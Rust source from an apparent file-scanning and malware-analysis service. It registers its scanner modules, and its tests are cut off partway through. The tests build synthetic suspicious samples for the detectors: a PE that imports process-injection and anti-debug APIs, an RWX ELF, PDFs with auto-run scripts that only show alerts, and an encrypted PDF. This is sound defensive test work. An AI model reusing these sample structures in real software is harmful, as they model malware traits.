pub mod ai_instructions;
pub mod ai_models;
pub mod binary_inspector;
mod bitcoin;
pub mod cdr;
pub mod characterize;
pub mod clamav;
pub mod data_uri;
mod disk_image;
pub mod dlp;
pub mod drawings;
pub mod embedded;
pub mod external_intel;
pub mod extract;
pub mod frankenstrings;
mod hidden_orders;
mod hidden_text;
pub mod icap_av;
mod lockfiles;
pub mod mde;
pub mod metadefender_core;
mod model_inspector;
pub mod net_guard;
mod office_pictures;
pub mod office_text;
mod old_office;
pub mod ole2_text;
pub mod outbound_proxy;
mod outlook;
mod page_text;
pub mod pdf_extras;
mod pdf_seen;
mod pdf_squares;
mod pdf_strings;
mod pdf_strips;
pub mod pdf_text;
mod pe_ordinals;
pub mod picture_text;
pub mod pictures_to_show;
mod qr_code_reader;
pub mod qr_codes;
pub mod safe_text;
mod safelist_badlist;
pub mod sbom_vuln;
pub mod script_doc;
pub mod sdk;
pub mod security_labels;
pub mod settings;
mod sheet_text;
mod shortcuts;
mod svg_squares;
mod text_looks;
pub mod threat_feeds;
pub mod tip;
mod versions;
pub mod visible_text;
mod xls;
mod xlsb;
pub mod xml_text;
mod yara_condition;
pub mod yara_scanner;
mod yara_strings;

use std::sync::Arc;

use gantry_models::Signature;

/// `temp_data` key a service sets when it could not look at all of its input. The dispatcher records
/// it as an error, so the scan is reported as incomplete rather than clean.
pub const SCAN_INCOMPLETE_KEY: &str = "scan_incomplete";

/// The same, for a reason that has nothing to do with the file, such as an appliance that did not
/// answer. Scanning the file again later may succeed.
pub const SCAN_UNAVAILABLE_KEY: &str = "scan_unavailable";

/// `temp_data` key a service sets when it expects to know more later. The result is not reused.
pub const RESULT_NOT_FINAL_KEY: &str = "result_not_final";

pub use binary_inspector::BinaryInspectorService;
pub use cdr::{
    apply_image_watermark, apply_pdf_watermark, decode_encoded_words, disarm_bytes,
    extract_mime_parts, file_name::safe_name, percent_encoded, preceded_document, protect_bytes,
    recording_notes, CdrReport, CdrSanitizerService, DisarmedElement, MimePart, MimePartKind,
    Preceded,
};
pub use characterize::CharacterizeService;
pub use clamav::{
    check_clamd_health, parse_clamd_response, parse_clamd_version_banner, ping_clamd_tcp,
    scan_clamd_tcp, version_clamd_tcp, ClamAvHealthSnapshot, ClamAvService, ClamScanOutcome,
};
pub use dlp::{
    au_abn_valid, au_acn_valid, au_medicare_valid, au_tfn_valid, redact_bytes_dlp, scan_bytes_dlp,
    DlpAction, DlpCategory, DlpCustomRule, DlpFinding, DlpPolicy, DlpReport, DlpSeverity,
    ProactiveDlpService,
};
pub use embedded::{rtf_objects, EmbeddedFile};
pub use external_intel::{is_tlp_red, CapeSandboxService, MetaDefenderService, VirusTotalService};
pub use extract::{files_inside, holds_encrypted_text, unpack_compressed, ExtractService, Packed};
pub use frankenstrings::FrankenStringsService;
pub use hidden_text::HiddenTextAnalyzerService;
pub use icap_av::{
    check_icap_av_health, extract_icap_threat, parse_icap_av_endpoints, probe_icap_av_endpoint,
    scan_icap_av_endpoint, IcapAvEndpoint, IcapAvEngineHealth, IcapAvHealthSnapshot,
    IcapAvScanOutcome, IcapMultiAvService,
};
pub use mde::{
    check_mde_local_health, mde_cloud_status, mde_local_fail_closed, parse_mdatp_health_json,
    parse_mdatp_scan_output, scan_bytes_mde_local, test_mde_cloud_connection, MdeCloudStatus,
    MdeCloudTestResult, MdeLocalHealth, MdeLocalScanOutcome, MicrosoftDefenderCloudService,
    MicrosoftDefenderService,
};
pub use metadefender_core::{
    check_metadefender_core_health, MetaDefenderCoreEngineHit, MetaDefenderCoreEngineInfo,
    MetaDefenderCoreHealthSnapshot, MetaDefenderCoreService,
};
pub use model_inspector::ModelInspectorService;
pub use old_office::{old_office_text, OldOfficeText};
pub use ole2_text::{read_ole2, wide_runs, wide_runs_in_noise, Ole2Stream};
pub use pdf_strings::{streams_without_text, strings_of_instructions};
pub use pdf_text::{pdf_shown_text, PdfText, ShownText};
pub use qr_code_reader::QrCodeReaderService;
pub use safe_text::{safe_text, LeftOut, SafeText};
pub use safelist_badlist::SafelistBadlistService;
pub use sbom_vuln::{
    add_configured_advisories, assess_bytes_sbom_vuln, build_cyclonedx_sbom, compare_versions,
    extract_components, CveSeverity, OfflineVulnDb, SbomComponent, SbomVulnReport, VulnAdvisory,
    VulnFinding, VulnSbomService,
};
pub use script_doc::ScriptDocAnalyzerService;
pub use sdk::{
    DefaultSignatureProvider, ExtractedArtifact, GantryService, InMemoryListLookup, ListLookup,
    ListLookupResult, ListMatch, NoopListLookup, ResultBuilder, ScanEngineAvailability,
    SectionBuilder, ServiceOutput, ServiceRequest, SignatureProvider, StaticSignatureProvider,
};
pub use threat_feeds::{
    check_true_file_type, fetch_metadefender_status, is_safe_for_community_upload,
    lookup_metadefender_ioc, parse_malwarebazaar_sha256_feed, parse_threatfox_json_feed,
    parse_yara_bundle,
};
pub use tip::{
    build_stix_bundle_for_alert, build_stix_bundle_for_submission, build_tip_http_client,
    fetch_tip_page, lookup_tip_ioc, parse_misp_attributes_response, parse_stix_bundle_to_badlist,
    parse_stix_pattern_to_badlist, push_submission_to_tip, test_tip_connector, tip_source_name,
    tlp_label_for_classification, TipConnectorConfig, TipConnectorPublic, TipKind, TipPage,
    TipPushResult, TipResume, TipSyncSummary, TipTestResult, STIX_TLP_AMBER_ID,
    STIX_TLP_AMBER_STRICT_ID, STIX_TLP_CLEAR_ID, STIX_TLP_GREEN_ID, STIX_TLP_RED_ID,
};
pub use visible_text::{
    displayed_text, message_in_invisible_characters, with_plain_letters,
    without_invisible_characters,
};
pub use yara_scanner::{
    check_rule, check_rules, compute_signatures_fingerprint, default_signatures, evaluate_rule,
    parse_yara_rules, superseded_builtin_signature_bodies, CompiledYaraRuleset, RuleMatch,
    StringMatch, YaraRule, YaraScannerService,
};

/// Instantiate all built-in pure-Rust Gantry analysis services in pipeline stage order.
pub fn builtin_services() -> Vec<Arc<dyn GantryService>> {
    vec![
        // Filter
        Arc::new(SafelistBadlistService::new()),
        // Extract
        Arc::new(ExtractService::new()),
        // Core
        Arc::new(CharacterizeService::new()),
        Arc::new(BinaryInspectorService::new()),
        Arc::new(FrankenStringsService::new()),
        Arc::new(YaraScannerService::new()),
        Arc::new(ScriptDocAnalyzerService::new()),
        Arc::new(QrCodeReaderService::new()),
        Arc::new(HiddenTextAnalyzerService::new()),
        Arc::new(ModelInspectorService::new()),
        Arc::new(ProactiveDlpService::new()),
        Arc::new(VulnSbomService::new()),
        Arc::new(ClamAvService::new()),
        Arc::new(IcapMultiAvService::new()),
        Arc::new(MetaDefenderCoreService::new()),
        Arc::new(MicrosoftDefenderService::new()),
        // Secondary
        Arc::new(MetaDefenderService::new()),
        Arc::new(VirusTotalService::new()),
        Arc::new(CapeSandboxService::new()),
        Arc::new(MicrosoftDefenderCloudService::new()),
        // Post
        Arc::new(CdrSanitizerService::new()),
    ]
}

/// Convenience re-export ensuring `gantry_services::default_signatures()` is directly available.
pub fn builtin_default_signatures() -> Vec<Signature> {
    default_signatures()
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;
    use std::io::{Cursor, Write};
    use std::sync::Arc;

    use base64::Engine as _;
    use chrono::Utc;
    use flate2::write::GzEncoder;
    use flate2::Compression;
    use gantry_identify::identify_bytes_with_name;
    use gantry_models::{
        BodyFormat, FileInfo, ListEntryType, ListSource, ServiceStage, Signature, SignatureStatus,
        Stats, DEFAULT_CLASSIFICATION,
    };
    use regex::Regex;
    use zip::write::SimpleFileOptions;
    use zip::ZipWriter;

    use super::*;

    fn make_request(
        file_name: &str,
        bytes: Vec<u8>,
        lists: Arc<dyn ListLookup>,
        signatures: Arc<dyn SignatureProvider>,
        deep_scan: bool,
    ) -> ServiceRequest {
        let ident = identify_bytes_with_name(&bytes, Some(file_name));
        let now = Utc::now();
        let file_info = FileInfo {
            sha256: ident.sha256.clone(),
            sha1: ident.sha1,
            md5: ident.md5,
            ssdeep: ident.ssdeep,
            tlsh: None,
            size: ident.size,
            file_type: ident.file_type,
            mime: Some(ident.mime),
            magic: ident.magic,
            entropy: ident.entropy,
            ascii: ident.ascii,
            hex: ident.hex,
            seen_first: now,
            seen_last: now,
            seen_count: 1,
            classification: DEFAULT_CLASSIFICATION.to_string(),
            expiry_ts: None,
            is_section_image: false,
            is_supplementary: false,
            labels: Vec::new(),
            uri_info: None,
        };
        ServiceRequest {
            sid: "test-sid-001".to_string(),
            sha256: ident.sha256,
            file_name: file_name.to_string(),
            file_bytes: Arc::new(bytes),
            file_info,
            depth: 0,
            max_depth: 3,
            deep_scan,
            service_params: BTreeMap::new(),
            temp_data: BTreeMap::new(),
            lists,
            signatures,
        }
    }

    fn make_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut buf = Cursor::new(Vec::new());
        {
            let mut zw = ZipWriter::new(&mut buf);
            let opts = SimpleFileOptions::default();
            for (name, content) in entries {
                zw.start_file(*name, opts).unwrap();
                zw.write_all(content).unwrap();
            }
            zw.finish().unwrap();
        }
        buf.into_inner()
    }

    /// Build a real, goblin-parseable 32-bit PE with a RWX UPX0 section + an import table
    /// importing injection, anti-debug, and network APIs.
    fn make_rich_pe32() -> Vec<u8> {
        let mut buf = vec![0u8; 0x1000];
        // DOS Header
        buf[0..2].copy_from_slice(b"MZ");
        buf[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());

        // PE Signature at 0x80
        let pe_off = 0x80usize;
        buf[pe_off..pe_off + 4].copy_from_slice(b"PE\0\0");

        // COFF Header (20 bytes at 0x84..0x98)
        let coff = pe_off + 4;
        buf[coff..coff + 2].copy_from_slice(&0x014Cu16.to_le_bytes()); // Machine: i386
        buf[coff + 2..coff + 4].copy_from_slice(&2u16.to_le_bytes()); // NumberOfSections: 2
        buf[coff + 4..coff + 8].copy_from_slice(&1_700_000_000u32.to_le_bytes()); // TimeDateStamp
        buf[coff + 16..coff + 18].copy_from_slice(&224u16.to_le_bytes()); // SizeOfOptionalHeader (PE32)
        buf[coff + 18..coff + 20].copy_from_slice(&0x0102u16.to_le_bytes()); // Characteristics: EXECUTABLE | 32BIT

        // Optional Header PE32 (224 bytes at 0x98..0x178)
        let opt = coff + 20;
        buf[opt..opt + 2].copy_from_slice(&0x010Bu16.to_le_bytes()); // Magic: PE32
        buf[opt + 16..opt + 20].copy_from_slice(&0x1000u32.to_le_bytes()); // AddressOfEntryPoint
        buf[opt + 28..opt + 32].copy_from_slice(&0x0040_0000u32.to_le_bytes()); // ImageBase
        buf[opt + 32..opt + 36].copy_from_slice(&0x1000u32.to_le_bytes()); // SectionAlignment
        buf[opt + 36..opt + 40].copy_from_slice(&0x200u32.to_le_bytes()); // FileAlignment
        buf[opt + 56..opt + 60].copy_from_slice(&0x3000u32.to_le_bytes()); // SizeOfImage
        buf[opt + 60..opt + 64].copy_from_slice(&0x400u32.to_le_bytes()); // SizeOfHeaders
        buf[opt + 68..opt + 70].copy_from_slice(&3u16.to_le_bytes()); // Subsystem: CUI
        buf[opt + 92..opt + 96].copy_from_slice(&16u32.to_le_bytes()); // NumberOfRvaAndSizes

        // Data Directory[1]: Import Table at RVA 0x2000 (file offset 0x600), size 0x40
        let dd_import = opt + 96 + 8;
        buf[dd_import..dd_import + 4].copy_from_slice(&0x2000u32.to_le_bytes());
        buf[dd_import + 4..dd_import + 8].copy_from_slice(&0x40u32.to_le_bytes());

        // Section Table at 0x178 (2 sections * 40 bytes)
        let sec_tbl = opt + 224;

        // Section 0: "UPX0" RWX at RVA 0x1000, file offset 0x400, size 0x200
        buf[sec_tbl..sec_tbl + 4].copy_from_slice(b"UPX0");
        buf[sec_tbl + 8..sec_tbl + 12].copy_from_slice(&0x200u32.to_le_bytes()); // VirtualSize
        buf[sec_tbl + 12..sec_tbl + 16].copy_from_slice(&0x1000u32.to_le_bytes()); // VirtualAddress
        buf[sec_tbl + 16..sec_tbl + 20].copy_from_slice(&0x200u32.to_le_bytes()); // SizeOfRawData
        buf[sec_tbl + 20..sec_tbl + 24].copy_from_slice(&0x400u32.to_le_bytes()); // PointerToRawData
        buf[sec_tbl + 36..sec_tbl + 40].copy_from_slice(&0xE000_0020u32.to_le_bytes()); // R|W|X|CODE

        // Section 1: ".idata" at RVA 0x2000, file offset 0x600, size 0x400
        let s1 = sec_tbl + 40;
        buf[s1..s1 + 6].copy_from_slice(b".idata");
        buf[s1 + 8..s1 + 12].copy_from_slice(&0x400u32.to_le_bytes()); // VirtualSize
        buf[s1 + 12..s1 + 16].copy_from_slice(&0x2000u32.to_le_bytes()); // VirtualAddress
        buf[s1 + 16..s1 + 20].copy_from_slice(&0x400u32.to_le_bytes()); // SizeOfRawData
        buf[s1 + 20..s1 + 24].copy_from_slice(&0x600u32.to_le_bytes()); // PointerToRawData
        buf[s1 + 36..s1 + 40].copy_from_slice(&0xC000_0040u32.to_le_bytes()); // R|W|INITIALIZED

        // Populate .idata (RVA 0x2000 -> file off 0x600; delta = 0x1A00)
        // Import Directory Entry 0 (20 bytes at 0x600): kernel32.dll
        // OriginalFirstThunk = RVA 0x2040 (off 0x640)
        // Name               = RVA 0x2080 (off 0x680)
        // FirstThunk         = RVA 0x2040 (off 0x640)
        let idata_off = 0x600usize;
        let idata_rva = 0x2000u32;
        let write_u32 = |b: &mut [u8], off: usize, v: u32| {
            b[off..off + 4].copy_from_slice(&v.to_le_bytes());
        };

        // Entry 0: kernel32.dll
        write_u32(&mut buf, idata_off, idata_rva + 0x40); // OriginalFirstThunk
        write_u32(&mut buf, idata_off + 12, idata_rva + 0x80); // Name RVA
        write_u32(&mut buf, idata_off + 16, idata_rva + 0x40); // FirstThunk

        // Entry 1: wininet.dll
        write_u32(&mut buf, idata_off + 20, idata_rva + 0x60);
        write_u32(&mut buf, idata_off + 20 + 12, idata_rva + 0x90);
        write_u32(&mut buf, idata_off + 20 + 16, idata_rva + 0x60);

        // DLL names
        buf[idata_off + 0x80..idata_off + 0x80 + 13].copy_from_slice(b"kernel32.dll\0");
        buf[idata_off + 0x90..idata_off + 0x90 + 12].copy_from_slice(b"wininet.dll\0");

        // Hint/Name entries starting at +0xA0
        let apis_k32: &[&[u8]] = &[
            b"VirtualAllocEx\0",
            b"WriteProcessMemory\0",
            b"CreateRemoteThread\0",
            b"IsDebuggerPresent\0",
        ];
        let mut cursor = 0xA0usize;
        for (idx, api) in apis_k32.iter().enumerate() {
            let entry_rva = idata_rva + cursor as u32;
            write_u32(&mut buf, idata_off + 0x40 + idx * 4, entry_rva);
            // 2-byte hint = 0, followed by ASCII name
            buf[idata_off + cursor + 2..idata_off + cursor + 2 + api.len()].copy_from_slice(api);
            cursor += 2 + api.len() + ((2 + api.len()) % 2);
        }

        // Wininet API
        let wininet_api = b"InternetOpenA\0";
        let wi_rva = idata_rva + cursor as u32;
        write_u32(&mut buf, idata_off + 0x60, wi_rva);
        buf[idata_off + cursor + 2..idata_off + cursor + 2 + wininet_api.len()]
            .copy_from_slice(wininet_api);

        buf
    }

    /// Build a real, goblin-parseable ELF64 with a RWX `.text` section.
    fn make_rwx_elf64() -> Vec<u8> {
        // ELF64 header (64 bytes) + .shstrtab at 0x40 (32 bytes) + .text at 0x60 (64 bytes)
        // + 3 section headers (3 * 64 = 192 bytes) at 0x100
        let mut buf = vec![0u8; 0x200];
        // e_ident
        buf[0..4].copy_from_slice(b"\x7FELF");
        buf[4] = 2; // ELFCLASS64
        buf[5] = 1; // ELFDATA2LSB
        buf[6] = 1; // EV_CURRENT
                    // e_type = ET_EXEC (2), e_machine = EM_X86_64 (62), e_version = 1
        buf[16..18].copy_from_slice(&2u16.to_le_bytes());
        buf[18..20].copy_from_slice(&62u16.to_le_bytes());
        buf[20..24].copy_from_slice(&1u32.to_le_bytes());
        // e_entry = 0x401000
        buf[24..32].copy_from_slice(&0x401000u64.to_le_bytes());
        // e_shoff = 0x100
        buf[40..48].copy_from_slice(&0x100u64.to_le_bytes());
        // e_ehsize = 64, e_shentsize = 64, e_shnum = 3, e_shstrndx = 1
        buf[52..54].copy_from_slice(&64u16.to_le_bytes());
        buf[58..60].copy_from_slice(&64u16.to_le_bytes());
        buf[60..62].copy_from_slice(&3u16.to_le_bytes());
        buf[62..64].copy_from_slice(&1u16.to_le_bytes());

        // .shstrtab at 0x40: "\0.shstrtab\0.text\0"
        let shstr = b"\0.shstrtab\0.text\0";
        buf[0x40..0x40 + shstr.len()].copy_from_slice(shstr);

        // Section 0: SHT_NULL (all zeros at 0x100..0x140)
        // Section 1: .shstrtab at 0x140
        let s1 = 0x140;
        buf[s1..s1 + 4].copy_from_slice(&1u32.to_le_bytes()); // sh_name -> ".shstrtab"
        buf[s1 + 4..s1 + 8].copy_from_slice(&3u32.to_le_bytes()); // SHT_STRTAB
        buf[s1 + 24..s1 + 32].copy_from_slice(&0x40u64.to_le_bytes()); // sh_offset
        buf[s1 + 32..s1 + 40].copy_from_slice(&(shstr.len() as u64).to_le_bytes()); // sh_size

        // Section 2: .text RWX at 0x180
        let s2 = 0x180;
        buf[s2..s2 + 4].copy_from_slice(&11u32.to_le_bytes()); // sh_name -> ".text"
        buf[s2 + 4..s2 + 8].copy_from_slice(&1u32.to_le_bytes()); // SHT_PROGBITS
        buf[s2 + 8..s2 + 16].copy_from_slice(&0x7u64.to_le_bytes()); // SHF_WRITE | SHF_ALLOC | SHF_EXECINSTR
        buf[s2 + 16..s2 + 24].copy_from_slice(&0x401000u64.to_le_bytes()); // sh_addr
        buf[s2 + 24..s2 + 32].copy_from_slice(&0x60u64.to_le_bytes()); // sh_offset
        buf[s2 + 32..s2 + 40].copy_from_slice(&64u64.to_le_bytes()); // sh_size

        buf
    }

    #[test]
    fn builtin_services_and_signatures_are_well_formed() {
        let services = builtin_services();
        assert_eq!(services.len(), 21);

        let mut names = std::collections::BTreeSet::new();
        for svc in &services {
            let spec = svc.spec();
            assert!(
                names.insert(spec.name.clone()),
                "duplicate service name {}",
                spec.name
            );
            assert!(!spec.description.is_empty());
            assert!(!spec.heuristics.is_empty());
            Regex::new(&spec.accepts).expect("valid accepts regex");
            if let Some(ref r) = spec.rejects {
                Regex::new(r).expect("valid rejects regex");
            }
        }
        assert_eq!(services[0].spec().stage, ServiceStage::Filter);
        assert_eq!(services[1].spec().stage, ServiceStage::Extract);

        let sigs = default_signatures();
        assert!(sigs.len() >= 10, "expected >= 10 default YARA signatures");
        for sig in &sigs {
            let parsed = parse_yara_rules(&sig.data)
                .unwrap_or_else(|e| panic!("failed to parse built-in rule {}: {e}", sig.name));
            assert!(!parsed.is_empty());
        }
    }

    #[tokio::test]
    async fn safelist_badlist_handles_bad_safe_and_deep_scan() {
        let svc = SafelistBadlistService::new();
        let data = b"sample-file-for-list-check".to_vec();
        let ident = identify_bytes_with_name(&data, Some("test.bin"));

        // 1. Badlist match -> +1000, SB-1, drop_file = false
        let mut lists = InMemoryListLookup::new();
        lists.add_badlist_hash(
            &ident.sha256,
            ListMatch {
                id: ident.sha256.clone(),
                entry_type: ListEntryType::File,
                matched_value: ident.sha256.clone(),
                classification: DEFAULT_CLASSIFICATION.to_string(),
                sources: vec![ListSource {
                    name: "threat_intel".to_string(),
                    source_type: "external".to_string(),
                    reason: vec!["Known trojan".to_string()],
                    classification: DEFAULT_CLASSIFICATION.to_string(),
                }],
            },
        );
        let req = make_request(
            "test.bin",
            data.clone(),
            Arc::new(lists),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out = svc.execute(&req).await.unwrap();
        assert_eq!(out.total_score(), 1000);
        assert!(!out.drop_file);
        assert_eq!(out.sections[0].heuristic.as_ref().unwrap().heur_id, "SB-1");

        // 2. Safelist match (normal scan) -> -1000, SB-2, drop_file = true
        let mut safe_lists = InMemoryListLookup::new();
        safe_lists.add_safelist_hash(
            &ident.md5,
            ListMatch {
                id: ident.sha256.clone(),
                entry_type: ListEntryType::File,
                matched_value: ident.md5.clone(),
                classification: DEFAULT_CLASSIFICATION.to_string(),
                sources: vec![ListSource {
                    name: "nsrl".to_string(),
                    source_type: "external".to_string(),
                    reason: vec!["Known good OS binary".to_string()],
                    classification: DEFAULT_CLASSIFICATION.to_string(),
                }],
            },
        );
        let safe_arc: Arc<dyn ListLookup> = Arc::new(safe_lists);
        let req_safe = make_request(
            "test.bin",
            data.clone(),
            safe_arc.clone(),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out_safe = svc.execute(&req_safe).await.unwrap();
        assert_eq!(out_safe.total_score(), -1000);
        assert!(out_safe.drop_file);
        assert_eq!(
            out_safe.sections[0].heuristic.as_ref().unwrap().heur_id,
            "SB-2"
        );

        // 3. Safelist match with deep_scan = true -> -1000, drop_file = false
        let req_deep = make_request(
            "test.bin",
            data,
            safe_arc,
            Arc::new(DefaultSignatureProvider),
            true,
        );
        let out_deep = svc.execute(&req_deep).await.unwrap();
        assert_eq!(out_deep.total_score(), -1000);
        assert!(!out_deep.drop_file);
    }

    #[tokio::test]
    async fn a_file_in_an_archive_that_is_too_large_is_passed_over_and_the_rest_is_scanned() {
        let video = vec![0u8; crate::cdr::largest_file() + 1];
        let mut program = vec![0u8; 0x200];
        program[..2].copy_from_slice(b"MZ");
        program[0x3C] = 0x80;
        program[0x80..0x84].copy_from_slice(b"PE\0\0");
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        let stored = zip::write::SimpleFileOptions::default()
            .compression_method(zip::CompressionMethod::Stored);
        for (name, content) in [("video.mp4", &video), ("setup.exe", &program)] {
            zip.start_file(name, stored).unwrap();
            zip.write_all(content).unwrap();
        }
        let zip = zip.finish().unwrap().into_inner();
        let request = make_request(
            "holiday.zip",
            zip,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        let out = ExtractService::new().execute(&request).await.unwrap();
        let rules: Vec<&str> = out
            .sections
            .iter()
            .filter_map(|s| s.heuristic.as_ref().map(|h| h.heur_id.as_str()))
            .collect();
        assert_eq!(rules, ["EXT-3"], "only the program counts");
        let reason = out.temp_data_updates[SCAN_INCOMPLETE_KEY].to_string();
        assert!(reason.contains("'video.mp4' is larger than"), "{reason}");
    }

    #[tokio::test]
    async fn the_xml_of_a_long_document_is_passed_on_as_one_file() {
        let slides: Vec<(String, String)> = (1..=1500)
            .map(|n| {
                (
                    format!("ppt/slides/slide{n}.xml"),
                    format!("<?xml version=\"1.0\"?><p:sld>Site {n}</p:sld>"),
                )
            })
            .collect();
        let mut program = vec![0u8; 0x200];
        program[..2].copy_from_slice(b"MZ");
        let mut parts: Vec<(&str, &[u8])> = vec![
            ("[Content_Types].xml", b"<?xml version=\"1.0\"?><Types/>"),
            // Somebody can call anything XML.
            ("ppt/embeddings/notes.xml", &program),
        ];
        parts.extend(
            slides
                .iter()
                .map(|(name, xml)| (name.as_str(), xml.as_bytes())),
        );
        let out = extracted("sites.pptx", make_zip(&parts)).await;
        assert!(!out.temp_data_updates.contains_key(SCAN_INCOMPLETE_KEY));
        let names: Vec<&str> = out
            .extracted
            .iter()
            .map(|file| file.name.as_str())
            .collect();
        assert_eq!(names, ["ppt_embeddings_notes.xml", "sites.pptx.parts.xml"]);
        let joined = String::from_utf8(out.extracted[1].data.to_vec()).unwrap();
        assert!(joined.starts_with("<?xml") && joined.contains("<p:sld>Site 1500</p:sld>"));
    }

    /// A PDF with scripts of three kinds and two attached files.
    fn make_pdf_with_contents() -> lopdf::Document {
        use lopdf::{dictionary, Object, Stream};
        let mut doc = lopdf::Document::with_version("1.7");
        let mut packed = |dict, content: &[u8]| {
            let mut stream = Stream::new(dict, content.to_vec());
            stream.compress().unwrap();
            doc.add_object(stream)
        };
        let script = packed(
            dictionary! {},
            b"app.alert('in a stream, which is long enough');",
        );
        let form = packed(
            dictionary! {},
            b"<xdp><template><script contentType=\"application/x-javascript\">if (1 &lt; 2) \
              app.alert('in a form');</script><script/></template></xdp>",
        );
        let kind = || dictionary! { "Type" => "EmbeddedFile" };
        let program = packed(kind(), &[b"MZ".as_slice(), &[0; 200]].concat());
        let notes = packed(kind(), b"notes that are attached, notes that are attached");
        let pages = doc.new_object_id();
        let page = doc.add_object(dictionary! { "Type" => "Page", "Parent" => pages });
        doc.objects.insert(
            pages,
            dictionary! { "Type" => "Pages", "Kids" => vec![page.into()], "Count" => 1 }.into(),
        );
        let attached = |name, file| {
            Object::from(dictionary! {
                "Type" => "Filespec",
                "UF" => Object::string_literal(name),
                "EF" => dictionary! { "F" => file },
            })
        };
        let action = |script| dictionary! { "S" => "JavaScript", "JS" => script };
        let catalog = doc.add_object(dictionary! {
            "Type" => "Catalog",
            "Pages" => pages,
            "OpenAction" => action(script.into()),
            "AA" => dictionary! { "WC" => action(Object::string_literal("app.alert('in place');")) },
            "AcroForm" => dictionary! { "XFA" => vec![Object::string_literal("template"), form.into()] },
            "AF" => vec![attached("setup.bin", program), attached("notes.txt", notes)],
        });
        doc.trailer.set("Root", catalog);
        doc.trailer
            .set("ID", vec![Object::string_literal("0123456789abcdef"); 2]);
        doc
    }

    async fn extracted(name: &str, bytes: Vec<u8>) -> ServiceOutput {
        let request = make_request(
            name,
            bytes,
            Arc::new(NoopListLookup),
            Arc::new(DefaultSignatureProvider),
            false,
        );
        ExtractService::new().execute(&request).await.unwrap()
    }

    fn fired(out: &ServiceOutput) -> Vec<&str> {
        let heuristics = out.sections.iter().filter_map(|s| s.heuristic.as_ref());
        heuristics.map(|h| h.heur_id.as_str()).collect()
    }

    #[tokio::test]
    async fn what_a_pdf_holds_is_analysed_too() {
        let mut plain = Vec::new();
        make_pdf_with_contents().save_to(&mut plain).unwrap();
        let mut packed = Vec::new();
        let options = lopdf::SaveOptions::builder()
            .use_object_streams(true)
            .use_xref_streams(true)
            .build();
        make_pdf_with_contents()
            .save_with_options(&mut packed, options)
            .unwrap();
        // Readers also find a PDF behind other bytes.
        let behind = [b"junk\n".as_slice(), &plain].concat();
        for pdf in [plain.clone(), packed, behind] {
            let out = extracted("form.pdf", pdf).await;
            let names: Vec<_> = out.extracted.iter().map(|f| f.name.as_str()).collect();
            assert_eq!(names, ["scripts.js", "setup.bin", "notes.txt"]);
            let scripts = String::from_utf8_lossy(&out.extracted[0].data);
            for script in [
                "in a stream",
                "in place",
                "if (1 < 2) app.alert('in a form')",
            ] {
                assert!(scripts.contains(script), "{script}: {scripts}");
            }
            assert_eq!(
                out.extracted[2].data.as_slice(),
                b"notes that are attached, notes that are attached"
            );
            assert!(!out.temp_data_updates.contains_key(SCAN_INCOMPLETE_KEY));
        }

        // Neither a PDF without any of this nor text about PDFs has something to unpack.
        let mut empty = make_pdf_with_contents();
        let root = empty
            .trailer
            .get(b"Root")
            .and_then(lopdf::Object::as_reference)
            .unwrap();
        for key in ["OpenAction", "AA", "AcroForm", "AF"] {
            let catalog = empty.objects.get_mut(&root).unwrap();
            catalog.as_dict_mut().unwrap().remove(key.as_bytes());
        }
        empty.prune_objects();
        let mut bytes = Vec::new();
        empty.save_to(&mut bytes).unwrap();
        for (name, bytes) in [
            ("a.pdf", bytes),
            (
                "a.txt",
                b"A PDF starts with %PDF-1.7 and a line break.".to_vec(),
            ),
        ] {
            let out = extracted(name, bytes).await;
            assert!(
                out.extracted.is_empty() && out.sections.is_empty(),
                "{name}"
            );
            assert!(
                !out.temp_data_updates.contains_key(SCAN_INCOMPLETE_KEY),
                "{name}"
            );
        }
    }

    #[tokio::test]
    async fn a_pdf_that_cannot_be_opened_is_not_called_scanned() {
        let locked = |password: &str| {
            let mut doc = make_pdf_with_contents();
            let version = lopdf::EncryptionVersion::V2 {
                document: &doc,
                owner_password: "owner",
                user_password: password,
                key_length: 128,
                permissions: lopdf::Permissions::all(),
            };
            let state = lopdf::EncryptionState::try_from(version).unwrap();
            doc.encrypt(&state).unwrap();
            let mut bytes = Vec::new();
            doc.save_to(&mut bytes).unwrap();
            bytes
        };
        let reason = |out: &ServiceOutput| {
            let reason = out.temp_data_updates.get(SCAN_INCOMPLETE_KEY);
            reason.map(ToString::to_string).unwrap_or_default()
        };

        // Nothing needs to be known to read this one.
        let out = extracted("restricted.pdf", locked("")).await;
        assert_eq!((out.extracted.len(), reason(&out).as_str()), (3, ""));

        // A password that is tried on archives too. What is inside is found in the copy.
        let out = extracted("a.pdf", locked("infected")).await;
        assert_eq!((fired(&out), reason(&out).as_str()), (vec!["EXT-1"], ""));
        let [copy] = out.extracted.as_slice() else {
            panic!("{:?}", out.extracted.len())
        };
        assert_eq!(
            extracted("a.pdf", copy.data.to_vec()).await.extracted.len(),
            3
        );

        let out = extracted("a.pdf", locked("not to be guessed")).await;
        assert_eq!((fired(&out), out.extracted.len()), (vec!["EXT-1"], 0));
        assert!(
            reason(&out).contains("no known password"),
            "{}",
            reason(&out)
        );

        let out = extracted("a.pdf", b"%PDF-1.7\nnothing else".to_vec()).await;
        assert!(reason(&out).contains("damaged"), "{}", reason(&out));
    }

    #[tokio::test]
    async fn only_what_could_run_counts_as_active_content() {
        let svg = |doctype: &str| {
            format!(
                "<?xml version=\"1.0\"?>\n{doctype}\n<svg xmlns=\"http://www.w3.org/2000/svg\"/>"
            )
        };
        let mail = |body: &str| {
            format!(
                "Received: from a (b [192.0.2.1]) by c; Mon, 1 Jan 2026 00:00:00 +0000\r\n\
                 From: a@example.org\r\nTo: b@example.org\r\nSubject: Hello\r\n\
                 MIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n{body}\r\n"
            )
        };
        let page =
            |head: &str| format!("<!DOCTYPE html><html><head>{head}</head><body>a</body></html>");
        let style = "<link rel=\"stylesheet\" href=\"a.css\"><style>p { color: red }</style>";
        for (name, content, expected) in [
            ("a.html", page(style), vec![]),
            ("a.html", page("<script>a()</script>"), vec!["CDR-3"]),
            (
                "a.html",
                page("<meta http-equiv=\"refresh\" content=\"0;url=b\">"),
                vec!["CDR-1"],
            ),
            (
                "a.svg",
